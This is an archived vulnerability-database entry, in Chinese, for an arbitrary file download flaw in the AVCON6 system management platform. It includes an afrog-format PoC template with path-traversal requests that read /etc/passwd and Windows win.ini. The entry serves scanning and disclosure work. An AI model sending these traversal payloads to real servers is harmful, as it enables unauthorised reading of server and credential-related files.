---
title: 'avcon6-org-execl-file-download: AVCON6 系统管理平台 org_execl_download.action 任意文件下载漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: AVCON6 系统管理平台
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/avcon6-org-execl-file-download.yaml
biupoc_url: https://poc.biu.life/ti/GvXqF_ET4hmsdnnIRr1QZ1nDZQJqz8qvai3YzzbtqdOCl7VY3iCkAkNcjVJmUpt_2ZXY8culQrElnPvULYaL-bYzn1kVF_f-p3dcv8RUkeg2zuoW-YSdaV481CHAJo3g_TE7WYIJT80csLUl7CRda-B1DoS86QU7ps2FT0QS
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-org_execl_download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/626215120
- https://www.ddpoc.com/DVB-2021-3194.html
- https://avd.aliyun.com/detail?id=AVD-2021-901315
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/AVCON6%20%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20org_execl_download.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-91080
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0103987
- https://www.ddosi.org/vulnerability-wiki/
---

# avcon6-org-execl-file-download: AVCON6 系统管理平台 org_execl_download.action 任意文件下载漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GvXqF_ET4hmsdnnIRr1QZ1nDZQJqz8qvai3YzzbtqdOCl7VY3iCkAkNcjVJmUpt_2ZXY8culQrElnPvULYaL-bYzn1kVF_f-p3dcv8RUkeg2zuoW-YSdaV481CHAJo3g_TE7WYIJT80csLUl7CRda-B1DoS86QU7ps2FT0QS) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：AVCON6 系统管理平台
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

AVCON6 系统管理平台 org_execl_download.action存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器任意文件 app="AVCON-6"

## PoC

```yaml
id: avcon6-org-execl-file-download

info:
  name: AVCON6 系统管理平台 org_execl_download.action 任意文件下载漏洞
  author: daffainfo
  severity: high
  verified: false
  description: |-
    AVCON6 系统管理平台 org_execl_download.action存在任意文件下载漏洞，攻击者通过漏洞可以下载服务器任意文件 app="AVCON-6"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/AVCON6%20%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20org_execl_download.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
  tags: avcon6,download,fileread
  created: 2023/07/26

rules:
  linux0:
    request:
      method: GET
      path: /org_execl_download.action?filename=../../../../../../../../../../../../../etc/passwd
    expression: response.status == 200 && "root:.*?:[0-9]*:[0-9]*:".bmatches(response.body)
  windows0:
    request:
      method: GET
      path: /org_execl_download.action?filename=../../../../../../../../../../../../../Windows/win.ini
    expression: response.status == 200 && response.body.bcontains(b"bit app support") && response.body.bcontains(b"fonts") && response.body.bcontains(b"extensions")
expression: linux0() || windows0()
```

独立文件：[`pocs/2025/2025_avcon6-org-execl-file-download-avcon6-系统管理平台-org-execl-download-action-任意文件下载漏洞.yaml`](../../pocs/2025/2025_avcon6-org-execl-file-download-avcon6-系统管理平台-org-execl-download-action-任意文件下载漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/avcon6-org-execl-file-download.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/AVCON6-%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0-org_execl_download.action-%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/626215120
- https://www.ddpoc.com/DVB-2021-3194.html
- https://avd.aliyun.com/detail?id=AVD-2021-901315
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/AVCON6%20%E7%B3%BB%E7%BB%9F%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0%20org_execl_download.action%20%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8B%E8%BD%BD%E6%BC%8F%E6%B4%9E.md
- https://qkl.seebug.org/vuldb/ssvid-91080
- https://wy.zone.ci/bug_detail.php?wybug_id=wooyun-2015-0103987
- https://www.ddosi.org/vulnerability-wiki/
